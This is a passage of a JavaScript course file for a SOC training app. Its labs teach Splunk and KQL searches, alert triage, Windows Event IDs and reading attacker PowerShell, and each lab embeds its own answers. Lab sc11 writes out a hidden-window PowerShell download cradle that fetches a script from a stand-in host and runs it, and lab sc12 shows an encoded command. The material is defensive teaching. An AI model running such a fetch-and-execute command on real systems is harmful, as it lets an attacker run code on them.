/* Study Coach: SOC Skills topic (16 labs) and weekly Boss labs (8 labs). Adds to window.COACH. */
(function () {
if (!window.COACH) return;
const N = (id, x, y, l, c = 'p') => ({ id, t: 'node', x, y, l, c });
const B = (id, x, y, n, l, c = 'p') => ({ id, t: 'box', x, y, n, l, c });
const C = (id, x, y, l, c = 'p') => ({ id, t: 'chip', x, y, l, c });
const T = (id, x, y, l) => ({ id, t: 'txt', x, y, l, c: 'm' });

const AUTH = 'Dec  8 03:14:07 web01 sshd[2211]: Failed password for root from 185.220.101.4 port 52144 ssh2\nDec  8 03:14:09 web01 sshd[2213]: Failed password for admin from 185.220.101.4 port 52150 ssh2\nDec  8 03:15:31 web01 sshd[2240]: Accepted password for gaby from 10.0.0.9 port 50022 ssh2';

window.COACH.TOPICS.push(
  { id: 'sc', name: 'SOC Skills', badge: 'SOC', color: '#2dd4bf', blurb: 'Splunk and KQL searches, attacker PowerShell, and alert triage. Straight at SAL1.', shell: 'spl' },
  { id: 'bs', name: 'Boss labs', badge: 'Bx', color: '#f472b6', blurb: 'One mixed challenge a week that pulls several topics into a real investigation.', shell: 'sh' }
);

const L = [
/* ============================ SOC SKILLS ============================ */
{ id: 'sc1', topic: 'sc', week: 1, title: 'Your first Splunk search', min: 11,
  analogy: 'A SIEM is a library that keeps every log from every machine. A search is asking the librarian for the right pages.',
  learn: [
    'A [[SIEM|Security Information and Event Management: one system that collects logs from all of a company\'s machines so analysts can search them in one place.]] gathers logs from servers, laptops and firewalls. Splunk is one of the most common, and it uses a search language called [[SPL|Search Processing Language: Splunk\'s query language. You type what to find, then pipe it into commands that count, sort or reshape it.]].',
    'Logs are stored in an [[index|A named bucket of logs in Splunk, like a shelf in the library. Searching index=main only looks on that shelf.]]. The simplest search names the index and some words to match: `index=main "Failed password"` finds every event on the main shelf with that phrase.'
  ],
  steps: ['Pick the shelf: `index=main`', 'Add the phrase in quotes: `"Failed password"`', 'Quotes keep the two words together as one phrase'],
  viz: { file: 'Splunk search', lang: 'spl', code: ['index=main "Failed password"'], steps: [
    { ln: 0, cap: 'Logs from every machine flow into the SIEM', add: [N('w', 12, 22, 'web01', 'b'), N('d', 12, 50, 'dc01', 'b'), N('f', 12, 78, 'fw01', 'b'), B('s', 50, 50, 'SIEM', 'index=main', 'p')], e: [['w', 's'], ['d', 's'], ['f', 's']] },
    { ln: 0, cap: 'index=main picks which shelf to look on', set: { s: { l: 'main shelf', c: 'a' } } },
    { ln: 0, cap: 'The quoted phrase keeps only matching events', add: [C('r', 86, 50, '2 events', 'g')], e: [['w', 's'], ['d', 's'], ['f', 's'], ['s', 'r']] }
  ] },
  task: { mode: 'spl', prompt: 'Search the **main** index for events containing the phrase **Failed password**.', given: '# sample events in index=main\n' + AUTH,
    accept: ['index=main "Failed password"'],
    mistakes: [
      [/^\s*index\s*=\s*main\s+Failed\s+password\s*$/i, 'Without quotes, Splunk looks for the two words anywhere in the event, in any order. Quotes keep the phrase together.'],
      [/index\s*:\s*main/i, 'Splunk uses = between a field and its value: index=main'],
      [/^\s*"Failed password"\s*$/i, 'Good phrase! Also name the shelf with index=main so you only search where these logs live.']
    ],
    hints: ['Two parts: the index, then the phrase in quotes.', 'index=main "Failed ________"'],
    sol: 'index=main "Failed password"', out: '2 events (last 24 hours)\n03:14:07 web01 Failed password for root from 185.220.101.4\n03:14:09 web01 Failed password for admin from 185.220.101.4' },
  check: [
    { q: 'What does index=main do in a Splunk search?', o: ['Picks which bucket of logs to search', 'Sorts the results', 'Deletes old logs'], a: 0, why: 'An index is a named bucket of logs. Naming it tells Splunk which shelf to search, which is also faster.' },
    { q: 'Why put "Failed password" in quotes?', o: ['Splunk requires quotes around all words', 'So the two words are matched together as one phrase', 'To make the search case-sensitive'], a: 1, why: 'Quotes turn the words into one exact phrase. Without them, an event with "failed" and "password" far apart would also match.' }
  ],
  soc: 'Almost every shift starts with a search like this: an alert names a machine or a phrase, and you pull the raw events to see what really happened.',
  wsl: 'Splunk has a free trial and TryHackMe has Splunk rooms (like "Splunk: Basics") where you can run these exact searches.' },

{ id: 'sc2', topic: 'sc', week: 1, title: 'Reading an alert: the 5 Ws', min: 10,
  analogy: 'An alert is a smoke detector going off. Before grabbing the hose, you check which room, when, and whether it\'s just toast.',
  learn: [
    'Every alert answers the five Ws: **who** (user), **what** (the action), **where** (host), **when** (time), and **from where** (the [[source IP|The address the activity came from. Attackers often show up as an outside IP your company has never seen before.]]).',
    'Your first job in [[triage|Quickly sorting alerts by how real and how urgent they are, like a nurse deciding who sees the doctor first.]] is to pull those facts out before you decide anything. The source IP is usually the first thing you look up.'
  ],
  steps: ['Read the alert top to bottom', 'Find the field named src_ip', 'Note it: it\'s what you search for next'],
  viz: { file: 'alert.json', lang: 'text', code: ['rule: SSH brute force', 'host: web01', 'user: root', 'src_ip: 185.220.101.4', 'time: 03:14 UTC'], steps: [
    { ln: 0, cap: 'What: the rule that fired', add: [C('w', 50, 14, 'SSH brute force', 'r')] },
    { ln: [1, 2], cap: 'Where and who: host web01, user root', add: [B('h', 26, 50, 'host', 'web01', 'b'), B('u', 74, 50, 'user', 'root', 'a')], e: [['w', 'h'], ['w', 'u']] },
    { ln: 3, cap: 'From where: the source IP to investigate', add: [B('ip', 50, 84, 'src_ip', '185.220.101.4', 'r')], e: [['w', 'h'], ['w', 'u'], ['h', 'ip']] },
    { ln: 4, cap: 'When: 03:14, outside working hours', add: [C('t', 86, 84, '03:14', 'm')] }
  ] },
  task: { mode: 'text', prompt: 'Read the alert. Type the **source IP** you would investigate first.', given: 'ALERT  SSH brute force (high)\nhost:    web01\nuser:    root\nsrc_ip:  185.220.101.4\ndst_ip:  10.0.1.15\ncount:   212 failures in 10 min',
    accept: ['185.220.101.4'],
    mistakes: [
      [/10\.0\.1\.15/, 'That\'s the destination: your own server being attacked. The source is where the attempts come from.'],
      [/web01/i, 'web01 is the host being hit. The question asks for the source IP address.'],
      [/212/, 'That\'s how many failures. Look for the field named src_ip.']
    ],
    hints: ['Source means where it came from. Look for "src".', 'It\'s the value on the src_ip line.'],
    sol: '185.220.101.4', out: 'Noted. Next step: search the SIEM for everything this IP did.' },
  check: [
    { q: 'An alert fired at 03:14 for user root from an outside IP. Which detail makes it more worrying?', o: ['It happened at night on a privileged account', 'The host has a name', 'The alert has a rule name'], a: 0, why: 'Odd hours plus a powerful account like root are classic signs of a real attack, not a staff mistake.' }
  ],
  soc: 'SAL1 triage questions boil down to this: pull the who, what, where, when and from where before you decide if an alert is real.' },

{ id: 'sc3', topic: 'sc', week: 2, title: 'Fields: sourcetype and host', min: 11,
  analogy: 'Fields are labels on every page in the library: which machine wrote it and what kind of log it is. Filter by label instead of reading everything.',
  learn: [
    'Splunk splits each event into [[fields|Named pieces of an event, like host, user or src_ip. You can filter on them with field=value.]]. Two you\'ll use constantly: `host` (which machine) and `sourcetype` (what kind of log, like `linux_secure` for Linux logins).',
    'Stack filters with spaces: `index=main sourcetype=linux_secure host=web01`. Spaces between filters mean AND, so every condition must be true. Order doesn\'t matter.'
  ],
  steps: ['Start with the shelf: `index=main`', 'Add the log type: `sourcetype=linux_secure`', 'Add the machine: `host=web01`'],
  viz: { file: 'Splunk search', lang: 'spl', code: ['index=main sourcetype=linux_secure host=web01'], steps: [
    { ln: 0, cap: 'index=main: 1.2 million events', add: [B('a', 16, 50, 'index', '1.2M events', 'm')] },
    { ln: 0, cap: 'sourcetype=linux_secure: only login logs', add: [B('b', 50, 50, 'sourcetype', '48K events', 'b')], e: [['a', 'b']] },
    { ln: 0, cap: 'host=web01: only that one server', add: [B('c', 84, 50, 'host', '312 events', 'g')], e: [['a', 'b'], ['b', 'c']] },
    { ln: 0, cap: 'Each filter shrinks the pile. Faster, and less noise', add: [T('n', 50, 84, 'space between filters = AND')] }
  ] },
  task: { mode: 'spl', prompt: 'Search index **main** for **linux_secure** events from host **web01**.',
    accept: ['index=main sourcetype=linux_secure host=web01'],
    mistakes: [
      [/\bAND\b|\band\b/, 'That works in Splunk too, but you don\'t need AND: a space between filters already means AND.'],
      [/source\s*=/i, 'Close: the field is sourcetype (one word), not source.'],
      [/host\s*=\s*web\s+01/i, 'Host names are exact: web01 with no space.'],
      [/:/, 'Splunk fields use = not a colon: host=web01']
    ],
    hints: ['Three field=value filters separated by spaces.', 'index=main sourcetype=________ host=web01'],
    sol: 'index=main sourcetype=linux_secure host=web01', out: '312 events (last 24 hours)' },
  check: [
    { q: 'In Splunk, what does a space between two filters mean?', o: ['OR', 'AND', 'Ignore the second one'], a: 1, why: 'Splunk treats spaces as AND, so every filter must match. Use OR explicitly when you want either one.' }
  ],
  soc: 'Narrowing by host and sourcetype is how you scope an investigation to one machine without drowning in a million unrelated events.' },

{ id: 'sc4', topic: 'sc', week: 2, title: 'stats count by: summarize', min: 13,
  analogy: 'stats is a tally sheet: instead of reading 2,000 receipts, you get one line per customer with a total.',
  learn: [
    'After a search, a pipe `|` sends the results into a command, just like in Linux. `stats count by src_ip` makes one row per source IP with how many events each one had.',
    'This turns thousands of events into a short table you can read in seconds. The [[by clause|The field stats groups on. "count by src_ip" means one row for each different src_ip value.]] decides what each row is.'
  ],
  steps: ['Search first: `index=main "Failed password"`', 'Pipe it: `|`', 'Tally per IP: `stats count by src_ip`'],
  viz: { file: 'Splunk search', lang: 'spl', code: ['index=main "Failed password"', '| stats count by src_ip'], steps: [
    { ln: 0, cap: 'The search returns every failed login event', add: [C('e1', 16, 26, '185.220.101.4', 'r'), C('e2', 16, 44, '185.220.101.4', 'r'), C('e3', 16, 62, '10.0.0.9', 'b'), C('e4', 16, 80, '185.220.101.4', 'r')] },
    { ln: 1, cap: 'stats groups the events by src_ip', add: [B('s', 52, 52, 'stats', 'count by src_ip', 'p')], e: [['e1', 's'], ['e2', 's'], ['e3', 's'], ['e4', 's']] },
    { ln: 1, cap: 'One row per IP, with a count', rm: ['e1', 'e2', 'e3', 'e4'], add: [B('r1', 86, 38, '185.220.101.4', '211', 'r'), B('r2', 86, 70, '10.0.0.9', '1', 'b')], e: [['s', 'r1'], ['s', 'r2']] }
  ] },
  task: { mode: 'spl', prompt: 'Search index **main** for **"Failed password"**, then count events **by src_ip**.',
    accept: ['index=main "Failed password" | stats count by src_ip'],
    mistakes: [
      [/count\s+src_ip/i, 'Add the word by: stats count by src_ip'],
      [/stats\s+by/i, 'Tell stats what to calculate first: stats count by src_ip'],
      [/\|\s*count/i, 'count lives inside stats: | stats count by src_ip']
    ],
    hints: ['Search, then a pipe, then stats.', 'index=main "Failed password" | stats count by ______'],
    sol: 'index=main "Failed password" | stats count by src_ip', out: 'src_ip            count\n185.220.101.4       211\n10.0.0.9              1' },
  check: [
    { q: 'What does "stats count by user" give you?', o: ['Every raw event', 'One row per user with how many events they had', 'The total number of users only'], a: 1, why: 'The by field decides the rows. Each distinct user gets one row and a count.' }
  ],
  soc: 'stats count by src_ip is the fastest way to spot a brute force: one IP with hundreds of failures jumps right out of the table.' },

{ id: 'sc5', topic: 'sc', week: 3, title: 'sort and head: top offenders', min: 12,
  analogy: 'After tallying, you line people up from tallest to shortest and only call the first five forward.',
  learn: [
    'Pipes keep stacking. After `stats count by src_ip`, add `| sort -count` to put the biggest counts first. The minus sign means [[descending|Largest first. Without the minus, sort goes smallest first.]].',
    'Then `| head 5` keeps only the top five rows. Search, tally, sort, trim: that\'s the shape of a huge share of real SOC searches.'
  ],
  steps: ['Start from the stats search', 'Add `| sort -count` (biggest first)', 'Add `| head 5` (top five only)'],
  viz: { file: 'Splunk search', lang: 'spl', code: ['index=main "Failed password"', '| stats count by src_ip', '| sort -count', '| head 5'], steps: [
    { ln: [0, 1], cap: 'Tally per IP, in no particular order', add: [B('a', 20, 50, 'stats', '40 rows', 'p')] },
    { ln: 2, cap: 'sort -count puts the busiest IP on top', add: [B('b', 50, 50, 'sort', 'biggest first', 'a')], e: [['a', 'b']] },
    { ln: 3, cap: 'head 5 keeps only the top five', add: [B('c', 82, 50, 'head', '5 rows', 'g')], e: [['a', 'b'], ['b', 'c']] }
  ] },
  task: { mode: 'spl', prompt: 'Show the **top 5** source IPs by failed logins: search index **main** for **"Failed password"**, count **by src_ip**, sort **biggest first**, keep **5**.',
    accept: ['index=main "Failed password" | stats count by src_ip | sort -count | head 5'],
    mistakes: [
      [/sort\s+count/i, 'sort count goes smallest first. Add a minus for biggest first: sort -count'],
      [/head\s+-n/i, 'That\'s the Linux style. In Splunk it\'s just head 5'],
      [/head\s+5.*sort/i, 'Order matters: sort first, then head. Otherwise you keep 5 random rows and sort only those.']
    ],
    hints: ['Four parts joined by pipes: search | stats | sort | head', '... | stats count by src_ip | sort -count | head _'],
    sol: 'index=main "Failed password" | stats count by src_ip | sort -count | head 5', out: 'src_ip            count\n185.220.101.4       211\n45.83.64.12          88\n103.77.192.5         40\n10.0.0.9              3\n192.168.1.20          1' },
  check: [
    { q: 'What does the minus in sort -count do?', o: ['Removes the count column', 'Sorts biggest first', 'Subtracts one from each count'], a: 1, why: 'The minus means descending order, so the largest count comes first.' }
  ],
  soc: 'Top-talker searches are how you decide what to look at first when a dashboard lights up with thousands of events.' },

{ id: 'sc6', topic: 'sc', week: 3, title: 'Windows Event IDs', min: 11,
  analogy: 'Event IDs are like hospital codes: staff don\'t say "the patient\'s heart stopped", they say "code blue". 4625 is Windows\' code for a failed logon.',
  learn: [
    'Windows writes security activity to the Security log, and every kind of event has a number called an [[Event ID|A number Windows gives each type of event, so tools can filter on it. 4624 means a logon worked, 4625 means it failed.]].',
    'The ones every analyst knows: **4624** successful logon, **4625** failed logon, **4688** new process started, **4720** user account created. Many failures (4625) followed by a success (4624) from the same IP is a password guessing attack that worked.'
  ],
  steps: ['4624 = logon worked', '4625 = logon failed', '4688 = a program started', '4720 = a new user was created'],
  viz: { file: 'Security.evtx', lang: 'text', code: ['4625  logon failed   admin  45.83.64.12', '4625  logon failed   admin  45.83.64.12', '4624  logon success  admin  45.83.64.12', '4720  user created   backup$'], steps: [
    { ln: [0, 1], cap: 'Two failed logons for admin', add: [C('f1', 18, 30, '4625', 'r'), C('f2', 18, 56, '4625', 'r')] },
    { ln: 2, cap: 'Then a success from the same IP', add: [C('s', 50, 43, '4624', 'g')], e: [['f1', 's'], ['f2', 's']] },
    { ln: 3, cap: 'Then a new account appears: persistence', add: [C('u', 84, 43, '4720', 'a')], e: [['f1', 's'], ['f2', 's'], ['s', 'u']] },
    { ln: -1, cap: 'Fail, fail, success, new user: a break-in story', add: [T('n', 50, 84, 'guess -> get in -> stay in')] }
  ] },
  task: { mode: 'text', prompt: 'You want every **failed** Windows logon. Type the **Event ID** you would filter on.',
    accept: ['4625', 'eventid 4625', 'event id 4625', 'EventID=4625'],
    mistakes: [
      [/4624/, '4624 is a successful logon. Failed is one higher.'],
      [/4688/, '4688 is a new process starting. You want failed logons.'],
      [/4720/, '4720 is a new user account. You want failed logons.']
    ],
    hints: ['It\'s one number higher than a successful logon (4624).', '462_'],
    sol: '4625', out: 'Filter set: EventID = 4625 (failed logon)' },
  check: [
    { q: 'You see 30 events with ID 4625 then one 4624 for the same account and IP. What likely happened?', o: ['A password was guessed successfully', 'The user changed their password', 'Windows updated'], a: 0, why: 'Many failures then a success from the same source is the classic sign that a brute force attack worked.' },
    { q: 'Which Event ID means a new process started?', o: ['4688', '4720', '4625'], a: 0, why: '4688 records process creation, which is how you see what an attacker ran.' }
  ],
  soc: 'SAL1 and real SOC alerts assume you know 4624, 4625, 4688 and 4720 by heart. They are the alphabet of Windows investigations.' },

{ id: 'sc7', topic: 'sc', week: 4, title: 'KQL: your first query', min: 12,
  analogy: 'If SPL is talking to the Splunk librarian, KQL is talking to Microsoft\'s. Different accent, same idea: pick a shelf, then filter.',
  learn: [
    '[[KQL|Kusto Query Language: the query language for Microsoft Sentinel and Defender. Starts with a table name, then pipes into operators like where and summarize.]] is used in Microsoft Sentinel and Defender. A query starts with a [[table|A named set of logs in Sentinel, like SecurityEvent for Windows security events or SigninLogs for cloud sign-ins.]] name, then pipes into operators.',
    '`SecurityEvent | where EventID == 4625` keeps only failed logons. Note the double equals `==` for comparing, and that KQL is **case-sensitive**: `SecurityEvent` and `EventID` need those exact capitals.'
  ],
  steps: ['Name the table: `SecurityEvent`', 'Pipe: `|`', 'Filter: `where EventID == 4625`'],
  viz: { file: 'Sentinel query', lang: 'kql', code: ['SecurityEvent', '| where EventID == 4625'], steps: [
    { ln: 0, cap: 'Start with the table: every Windows security event', add: [B('t', 20, 50, 'table', 'SecurityEvent', 'b')] },
    { ln: 1, cap: 'where keeps only rows where the condition is true', add: [B('w', 56, 50, 'where', 'EventID == 4625', 'p')], e: [['t', 'w']] },
    { ln: 1, cap: 'Result: just the failed logons', add: [C('r', 88, 50, '412 rows', 'g')], e: [['t', 'w'], ['w', 'r']] }
  ] },
  task: { mode: 'kql', file: 'Sentinel query', rows: 2, prompt: 'From the **SecurityEvent** table, keep only rows where **EventID** equals **4625**.',
    accept: ['SecurityEvent | where EventID == 4625'],
    mistakes: [
      [/EventID\s*=\s*4625/, 'In KQL a single = assigns. To compare, use ==.'],
      [/securityevent|Securityevent/, 'KQL is case-sensitive: SecurityEvent with a capital S and E.'],
      [/eventid|EventId/, 'Column names are exact: EventID (capital I and D).'],
      [/^\s*where/, 'KQL starts with the table name, then pipes into where.'],
      [/index\s*=/, 'That\'s Splunk style. KQL starts with a table name like SecurityEvent.']
    ],
    hints: ['Table name, a pipe, then where.', 'SecurityEvent | where EventID == ____'],
    sol: 'SecurityEvent | where EventID == 4625', out: 'TimeGenerated         Account        IpAddress      EventID\n2026-12-08 03:14:07   CORP\\admin     45.83.64.12    4625\n2026-12-08 03:14:09   CORP\\admin     45.83.64.12    4625\n... 412 rows' },
  check: [
    { q: 'Which is correct KQL for "EventID equals 4624"?', o: ['EventID = 4624', 'EventID == 4624', 'EventID is 4624'], a: 1, why: 'KQL compares with ==. A single = is used for naming new columns.' }
  ],
  soc: 'Microsoft Sentinel and Defender are everywhere, so many SOC jobs expect basic KQL alongside Splunk.' },

{ id: 'sc8', topic: 'sc', week: 4, title: 'KQL summarize: count by', min: 13,
  analogy: 'summarize is KQL\'s tally sheet, the same job as Splunk\'s stats.',
  learn: [
    '`summarize count() by Account` makes one row per account with how many events it had. Note the parentheses: in KQL, `count()` is a function.',
    'Chain it after where: filter first so you only count what matters. Splunk `stats count by x` and KQL `summarize count() by x` are the same idea in two dialects.'
  ],
  steps: ['Table: `SecurityEvent`', 'Filter: `| where EventID == 4625`', 'Tally: `| summarize count() by Account`'],
  viz: { file: 'Sentinel query', lang: 'kql', code: ['SecurityEvent', '| where EventID == 4625', '| summarize count() by Account'], steps: [
    { ln: [0, 1], cap: 'Failed logons only', add: [B('w', 18, 50, 'where', '412 rows', 'p')] },
    { ln: 2, cap: 'summarize groups the rows by Account', add: [B('s', 52, 50, 'summarize', 'count() by Account', 'a')], e: [['w', 's']] },
    { ln: 2, cap: 'One row per account. admin stands out', add: [B('r1', 86, 32, 'CORP\\admin', '398', 'r'), B('r2', 86, 70, 'CORP\\gaby', '14', 'b')], e: [['w', 's'], ['s', 'r1'], ['s', 'r2']] }
  ] },
  task: { mode: 'kql', file: 'Sentinel query', rows: 3, prompt: 'From **SecurityEvent**, keep **EventID == 4625**, then **summarize count() by Account**.',
    accept: ['SecurityEvent | where EventID == 4625 | summarize count() by Account'],
    mistakes: [
      [/summarize\s+count\s+by/, 'In KQL count is a function, so it needs parentheses: count()'],
      [/stats\s+count/, 'stats is Splunk. KQL uses summarize count() by ...'],
      [/summarize[^|]*\|\s*where/, 'Filter first with where, then summarize, so you only count failed logons.']
    ],
    hints: ['Three parts: table | where | summarize', '... | summarize count() by _______'],
    sol: 'SecurityEvent | where EventID == 4625 | summarize count() by Account', out: 'Account        count_\nCORP\\admin       398\nCORP\\gaby         14' },
  check: [
    { q: 'What is the KQL twin of Splunk\'s "stats count by user"?', o: ['summarize count() by user', 'where count by user', 'project count user'], a: 0, why: 'summarize is KQL\'s aggregation operator, the same job as Splunk\'s stats.' }
  ],
  soc: 'Knowing both dialects means you can work in a Splunk SOC or a Microsoft SOC from day one.' },

{ id: 'sc9', topic: 'sc', week: 5, title: 'Time windows: earliest', min: 12,
  analogy: 'Searching all time is reading every newspaper ever printed. A time window is asking only for this morning\'s paper.',
  learn: [
    'In Splunk you can set the time in the search itself with `earliest=-24h`. The minus means "ago": `-24h` is 24 hours ago, `-7d` is 7 days ago, `-15m` is 15 minutes ago.',
    'Tight [[time windows|The start and end time a search covers. Smaller windows are faster and focus on the incident.]] make searches faster and keep old, unrelated events out of your results.'
  ],
  steps: ['Start the search: `index=main "Failed password"`', 'Add the window: `earliest=-24h`', 'Then tally: `| stats count by src_ip`'],
  viz: { file: 'Splunk search', lang: 'spl', code: ['index=main "Failed password" earliest=-24h', '| stats count by src_ip'], steps: [
    { ln: 0, cap: 'All time: years of events', add: [B('a', 20, 40, 'all time', '9.4M events', 'm')] },
    { ln: 0, cap: 'earliest=-24h: only the last day', add: [B('b', 54, 40, 'last 24h', '2,140 events', 'a')], e: [['a', 'b']] },
    { ln: 1, cap: 'Then the usual tally', add: [B('c', 86, 40, 'stats', '6 IPs', 'g')], e: [['a', 'b'], ['b', 'c']] },
    { ln: -1, cap: '-15m, -4h, -7d: number plus unit, with a minus', add: [T('n', 50, 80, 'm = minutes, h = hours, d = days')] }
  ] },
  task: { mode: 'spl', prompt: 'Search index **main** for **"Failed password"** in the **last 24 hours** (earliest=-24h), then count **by src_ip**.',
    accept: ['index=main "Failed password" earliest=-24h | stats count by src_ip'],
    mistakes: [
      [/earliest\s*=\s*24h/i, 'Add a minus: earliest=-24h means 24 hours ago.'],
      [/latest\s*=/i, 'latest sets the end of the window. Here you want the start: earliest=-24h'],
      [/\|\s*earliest/i, 'earliest goes in the first part, before any pipe, because it decides which events are searched.']
    ],
    hints: ['Put earliest=-24h right after the phrase, before the pipe.', 'index=main "Failed password" earliest=-___ | stats count by src_ip'],
    sol: 'index=main "Failed password" earliest=-24h | stats count by src_ip', out: 'src_ip            count\n185.220.101.4       211\n45.83.64.12          88\n...' },
  check: [
    { q: 'What does earliest=-7d mean?', o: ['Search from 7 days ago until now', 'Search only day 7', 'Ignore the last 7 days'], a: 0, why: 'earliest sets the start of the window. -7d means seven days ago, so you get the last week.' }
  ],
  soc: 'When an alert fires, you search a tight window around it first, then widen out to see when the attacker really started.' },

{ id: 'sc10', topic: 'sc', week: 5, title: 'KQL time: ago()', min: 12,
  analogy: 'ago() is a rewind button: ago(1h) jumps back one hour from right now.',
  learn: [
    'Every Sentinel table has a `TimeGenerated` column. To keep the last hour, compare it with `ago(1h)`: `where TimeGenerated > ago(1h)`.',
    '`SigninLogs` holds cloud sign-ins to Microsoft 365 and Azure. Watching recent sign-ins is how you catch [[impossible travel|Two sign-ins for one account from places too far apart to travel between in the time given, like London and Tokyo ten minutes apart.]] and stolen passwords.'
  ],
  steps: ['Table: `SigninLogs`', 'Pipe into where', 'Compare time: `TimeGenerated > ago(1h)`'],
  viz: { file: 'Sentinel query', lang: 'kql', code: ['SigninLogs', '| where TimeGenerated > ago(1h)'], steps: [
    { ln: 0, cap: 'SigninLogs: every cloud sign-in', add: [B('t', 18, 50, 'table', 'SigninLogs', 'b')] },
    { ln: 1, cap: 'ago(1h) means "one hour before now"', add: [C('a', 52, 24, 'now - 1h', 'a')] },
    { ln: 1, cap: 'Keep only rows newer than that', add: [B('w', 52, 60, 'where', 'TimeGenerated > ago(1h)', 'p'), C('r', 88, 60, '57 rows', 'g')], e: [['t', 'w'], ['w', 'r']] }
  ] },
  task: { mode: 'kql', file: 'Sentinel query', rows: 2, prompt: 'From **SigninLogs**, keep rows where **TimeGenerated** is newer than **ago(1h)**.',
    accept: ['SigninLogs | where TimeGenerated > ago(1h)', 'SigninLogs | where TimeGenerated >= ago(1h)'],
    mistakes: [
      [/TimeGenerated\s*<\s*ago/, 'That keeps rows OLDER than an hour. Newer than means greater than: >'],
      [/ago\s*\(\s*1\s*\)/, 'ago needs a unit: 1h for one hour.'],
      [/ago\s*\(\s*60m\s*\)/, '60m works too in real KQL! For this lab, use 1h.'],
      [/earliest/, 'earliest is Splunk. In KQL compare TimeGenerated with ago().']
    ],
    hints: ['where TimeGenerated > ago(...)', 'SigninLogs | where TimeGenerated > ago(__)'],
    sol: 'SigninLogs | where TimeGenerated > ago(1h)', out: 'TimeGenerated         UserPrincipalName       Location   Result\n2026-12-08 09:02:11   gaby@corp.com           US         Success\n2026-12-08 09:05:40   gaby@corp.com           RU         Success\n... 57 rows' },
  check: [
    { q: 'The same user signs in from the US and then Russia 3 minutes later. What is this called?', o: ['Impossible travel', 'Load balancing', 'Password reset'], a: 0, why: 'Nobody can travel that far in 3 minutes, so one of those sign-ins is probably an attacker using stolen credentials.' }
  ],
  soc: 'Recent sign-in hunts with ago() are a daily Sentinel task, especially when a user reports a phishing email.' },

{ id: 'sc11', topic: 'sc', week: 6, title: 'Reading PowerShell: download cradles', min: 13,
  analogy: 'A download cradle is a vending machine order: one line that fetches a script from the internet and runs it immediately, no questions asked.',
  learn: [
    '[[PowerShell|Windows\' command line and scripting language. Admins love it, and so do attackers, because it\'s on every Windows machine.]] is on every Windows machine, so attackers use it to fetch more tools. A common pattern is a [[download cradle|One PowerShell line that downloads a script from a web address and runs it in memory, without saving a file.]].',
    'Read it inside out: `(New-Object Net.WebClient).DownloadString(\'http://x/a.ps1\')` downloads text from a URL, and `IEX` (Invoke-Expression) runs that text as code. The URL tells you where the attacker\'s server is.'
  ],
  steps: ['Find DownloadString: it fetches from a URL', 'Find IEX: it runs what was fetched', 'Pull out the host in the URL: that\'s the attacker\'s server'],
  viz: { file: 'process command line', lang: 'ps', code: ['IEX (New-Object Net.WebClient).DownloadString(\'http://198.51.100.7/a.ps1\')'], steps: [
    { ln: 0, cap: 'New-Object Net.WebClient: build a little web browser', add: [B('wc', 20, 40, 'WebClient', 'web browser', 'b')] },
    { ln: 0, cap: 'DownloadString fetches the script as text', add: [N('srv', 56, 16, '198.51.100.7', 'r'), B('txt', 56, 60, 'a.ps1', 'script text', 'a')], e: [['wc', 'srv'], ['srv', 'txt']] },
    { ln: 0, cap: 'IEX runs that text right away, in memory', add: [B('iex', 88, 60, 'IEX', 'runs it', 'r')], e: [['wc', 'srv'], ['srv', 'txt'], ['txt', 'iex']] },
    { ln: -1, cap: 'No file is saved, so antivirus may never see it', add: [T('n', 50, 88, 'block and hunt the IP')] }
  ] },
  task: { mode: 'text', prompt: 'This ran on a finance laptop. Type the **IP address** of the server the script was downloaded from.', given: 'powershell.exe -nop -w hidden -c "IEX (New-Object Net.WebClient).DownloadString(\'http://198.51.100.7/a.ps1\')"',
    accept: ['198.51.100.7'],
    mistakes: [
      [/http/i, 'Just the IP address, without http:// or the file name.'],
      [/a\.ps1/i, 'a.ps1 is the script\'s file name. The question asks for the server\'s IP.'],
      [/127\.0\.0\.1|localhost/i, 'That\'s the laptop itself. Look inside the URL for the remote address.']
    ],
    hints: ['Look inside the URL in DownloadString(...)', 'It sits between http:// and /a.ps1'],
    sol: '198.51.100.7', out: 'Next: search the SIEM for any other machine that talked to 198.51.100.7, and block it at the firewall.' },
  check: [
    { q: 'In a download cradle, what does IEX do?', o: ['Saves the file to disk', 'Runs the downloaded text as code', 'Deletes the log'], a: 1, why: 'IEX is short for Invoke-Expression: it executes a string as PowerShell code, which is why attackers pair it with DownloadString.' },
    { q: 'Why is -w hidden suspicious?', o: ['It hides the window so the user doesn\'t notice', 'It makes PowerShell faster', 'It is required for downloads'], a: 0, why: 'Normal admin work rarely needs a hidden window. Attackers use it so the victim doesn\'t see anything pop up.' }
  ],
  soc: 'Command lines like this show up in EDR alerts and Event ID 4688. Pulling out the URL and IP is the first thing you do.' },

{ id: 'sc12', topic: 'sc', week: 6, title: 'Encoded commands: -enc', min: 13,
  analogy: '-enc is a letter written in a secret alphabet. It isn\'t really locked, anyone with the alphabet chart (Base64) can read it.',
  learn: [
    'PowerShell accepts `-EncodedCommand` (often shortened to `-enc`), followed by [[Base64|A way to write any data using only letters, digits, + and /. It hides text from casual eyes but is not encryption: anyone can decode it.]] text. Attackers use it to hide what they run from quick glances and simple filters.',
    'Decode it with a tool like [[CyberChef|A free web tool for decoding and transforming data. Analysts use "From Base64" then "Decode text (UTF-16LE)" for PowerShell.]]. PowerShell\'s Base64 is UTF-16, so the decoded text often shows a dot or gap between each letter.'
  ],
  steps: ['Spot -enc or -EncodedCommand', 'Copy the long string after it', 'Decode from Base64 (UTF-16LE)', 'Read the real command'],
  viz: { file: 'process command line', lang: 'ps', code: ['powershell.exe -enc dwBoAG8AYQBtAGkA'], steps: [
    { ln: 0, cap: '-enc says the next part is Base64', add: [B('e', 20, 40, 'encoded', 'dwBoAG8AYQBtAGkA', 'm')] },
    { ln: 0, cap: 'CyberChef: From Base64, then UTF-16LE', add: [B('cc', 54, 40, 'CyberChef', 'decode', 'b')], e: [['e', 'cc']] },
    { ln: 0, cap: 'The real command appears', add: [B('d', 86, 40, 'decoded', 'whoami', 'r')], e: [['e', 'cc'], ['cc', 'd']] },
    { ln: -1, cap: 'whoami: the attacker checking who they are', add: [T('n', 50, 80, 'classic first move after getting in')] }
  ] },
  task: { mode: 'text', prompt: 'You decoded the command below in CyberChef. Type the **command the attacker actually ran**.', given: 'powershell.exe -nop -enc dwBoAG8AYQBtAGkA\n\nCyberChef: From Base64 -> Decode text (UTF-16LE)\nOutput:  w h o a m i',
    accept: ['whoami'],
    mistakes: [
      [/w\s+h\s+o/i, 'Close! The gaps are just how UTF-16 shows up. Type it as one word.'],
      [/dwBo/i, 'That\'s still the encoded text. Type the decoded output.'],
      [/powershell/i, 'Just the command that was hidden inside, not powershell itself.']
    ],
